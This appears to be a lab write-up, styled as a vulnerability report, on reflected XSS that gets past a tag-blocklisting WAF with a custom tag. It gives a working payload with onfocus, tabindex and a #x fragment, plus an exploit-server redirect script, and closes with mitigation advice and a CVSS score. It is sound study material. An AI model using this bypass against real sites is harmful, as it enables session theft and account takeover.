# Title: Reflected XSS into HTML Context Bypassing WAF with Custom Tags

# **Description**

The application's search feature reflects user input into the HTML response body. A Web Application Firewall (WAF) is in place to block common XSS vectors by rejecting requests containing known HTML tags such as `<script>`, `<img>`, `<svg>`, `<iframe>`, and similar elements.

The WAF's blocklist is based on a fixed set of recognized tag names. It fails to account for **custom HTML tags** — arbitrary element names (e.g., `<x>`, `<customtag>`) that browsers accept and render as valid DOM nodes even though they carry no default behavior. Custom tags can still receive DOM events like `onfocus`.

The attack exploits two browser behaviors:

1. A custom tag with a `tabindex` attribute becomes **focusable** — it can be targeted by keyboard navigation or programmatically via a URL fragment.
2. A URL fragment (`#x`) causes the browser to automatically scroll to and **focus** the element with `id="x"` on page load.

By chaining these into a redirect hosted on an attacker-controlled server, the payload fires instantly when the victim follows the link — no click required.

# **Steps to Exploit**

1. Confirm the WAF blocks standard tags by testing `<script>alert(1)</script>` in the search bar — observe a blocked/empty response.
2. Test a custom tag: inject `<x>test</x>` and observe it is reflected unmodified in the HTML response, confirming the WAF does not block unknown tags.
3. Construct the full payload using a custom tag with `onfocus` and `tabindex`:
   ```
   <x id=x tabindex=1 onfocus=alert(document.cookie)>
   ```
4. URL-encode the payload and embed it in a `location` redirect script on the Exploit Server, appending `#x` to the URL so the browser auto-focuses the injected element:
   ```html
   <script>
   location = 'https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cx+id%3Dx+tabindex%3D1+onfocus%3Dalert(document.cookie)%3E#x';
   </script>
   ```
5. Click **Store** and **Deliver exploit to victim**. When the victim's browser loads the exploit page, it redirects to the search URL, reflects the custom tag into the DOM, and the `#x` fragment immediately focuses the element, firing `onfocus` and executing `alert(document.cookie)`.

# **Proof of Concept**

**Decoded payload reflected into HTML:**

```html
<x id=x tabindex=1 onfocus=alert(document.cookie)>
```

**URL-encoded form (as it appears in the GET request):**

```
?search=%3Cx+id%3Dx+tabindex%3D1+onfocus%3Dalert(document.cookie)%3E
```

**Exploit Server body delivering the attack:**

```html
<script>
location = 'https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cx+id%3Dx+tabindex%3D1+onfocus%3Dalert(document.cookie)%3E#x';
</script>
```

The URL fragment `#x` maps to the injected tag's `id=x`, triggering the browser to focus it immediately, which fires `onfocus`.

**Screenshot – `alert(document.cookie)` executing in the victim's browser:**

![Reflected XSS alert with cookie value](<images/Reflected XSS into HTML context with all tags blocked except custom ones.png>)

# **Impact**

- Reflected XSS execution in the victim's browser with no click required (auto-triggered via URL fragment).
- Session cookie theft and account takeover.
- Keylogging and credential harvesting on the affected page.
- Phishing content injection or full page defacement in the victim's browser session.
- WAF bypass demonstrates that blocklist-based defenses are fundamentally incomplete.

# **Mitigation / Remediation**

1. Implement **output encoding** on all reflected user input — HTML-encode `<`, `>`, `"`, `'`, and `&` before writing values into the HTML response.
2. Replace blocklist-based WAF rules with an **allowlist** approach: only permit a known safe set of characters or tokens in search inputs.
3. Deploy a strict **Content Security Policy** (CSP) header (`script-src 'nonce-...'`) to prevent inline event handler execution even if a payload is reflected.
4. Sanitize user input server-side using a context-aware library (e.g., DOMPurify for client-side, or OWASP Java HTML Sanitizer on the server).
5. Do not rely solely on a WAF as the last line of defense; apply defense in depth with proper encoding at the application layer.

# **CVSS Score**

CVSS v3.1 Score: **6.1 (Medium)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`

# **CVSS Justification**

| Metric | Value | Reasoning |
|---|---|---|
| Attack Vector | Network | Exploit is delivered remotely via a crafted URL |
| Attack Complexity | Low | No special preconditions; WAF bypass uses a trivially crafted custom tag |
| Privileges Required | None | No account or authentication needed to craft the payload |
| User Interaction | Required | Victim must visit the attacker-controlled exploit page (one click) |
| Scope | Changed | Script executes in the victim's browser session, a different security principal |
| Confidentiality | Low | Session cookies and page content exposed |
| Integrity | Low | Can inject or modify content in the victim's browser view |
| Availability | None | No denial-of-service effect observed |
